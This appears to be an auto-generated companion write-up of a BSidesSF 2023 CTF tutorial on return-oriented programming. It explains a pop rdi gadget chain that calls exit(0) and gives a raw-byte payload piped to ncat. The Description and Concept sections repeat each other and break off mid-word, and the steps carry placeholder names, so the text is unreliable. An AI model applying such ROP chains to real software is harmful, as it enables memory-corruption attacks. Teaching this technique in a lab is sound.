# tutorial1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-547B2A7C151F392C`
> Repository: BSidesSF/ctf-2023-release
> Original path: rop-petting-zoo-1/challenge/ui/levels/tutorial1.md
> Source: https://github.com/BSidesSF/ctf-2023-release/blob/d70810417443c014be4496ece97787db2d75e7ee/rop-petting-zoo-1/challenge/ui/levels/tutorial1.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 2023 Release
**Difficulty:** 

## Description

(If you're familiar with ROP already, go ahead and skip to Level 1!)* The basis of ROP is that you overwrite the call stack with your own call stack. Each element on the stack is either a pop, which moves the next thing on the stack into a register, or it's a function. If it's a function, the CPU "returns" directly to the top of the function, and the function acts as if it's being called. To begin, let's just write a function that exits cleanly (ie, with an error code of 0). That requires two things: First, we want to set the rdi register to zero (0) Second, we want to return to the exit(code) function Why set rdi to 0? rdi is the first parameter when a function is called (see x64 calling conventions, or mouseover one of the functions in the sidebar), and we want the parameter to exit to be 0 for a clean exit. Then we want to jump straight to exit! To do those two things: Click on pop rd

## Concept

(If you're familiar with ROP already, go ahead and skip to Level 1!)* The basis of ROP is that you overwrite the call stack with your own call stack. Each element on the stack is either a pop, which moves the next thing on the stack into a register, or it's a function. If it's a function, the CPU "returns" directly to the top of the function, and the function acts as if it's being called. To begin, let's just write a function that exits cleanly (ie, with an error code of 0). That requires two things: First, we want to set the rdi register to zero (0) Second, we want to return to the exit(code) function Why set rdi to 0? rdi is the first parameter when a function is called (see x64 calling conventions, or mouseover one of the functions in the sidebar), and we want the parameter to exit to be 0 for a clean exit. Then we want to jump straight to exit! To do those two things: Click on pop rd

## Objective

Reproduce the documented solution for tutorial1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
0000371300000000  0x13370000  pop rdi / ret ; <-- returns to a "pop" instruction
  0000000000000000  0x0         Constant (consumed by pop): 0 ; <-- this is what gets popped into rdi
  7011400000000000  0x401170    exit(code)    ; <-- since the 0 was popped, this is the next thing for "ret" to use

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** Process exited cleanly with exit code 0

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
echo -ne "\x00\x00\x37\x13\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x70\x11\x40\x00\x00\x00\x00\x00" | ncat
```

## Source

- Repository: `BSidesSF/ctf-2023-release`
- Path: `rop-petting-zoo-1/challenge/ui/levels/tutorial1.md`
- Commit: `d70810417443c014be4496ece97787db2d75e7ee`
- URL: https://github.com/BSidesSF/ctf-2023-release/blob/d70810417443c014be4496ece97787db2d75e7ee/rop-petting-zoo-1/challenge/ui/levels/tutorial1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
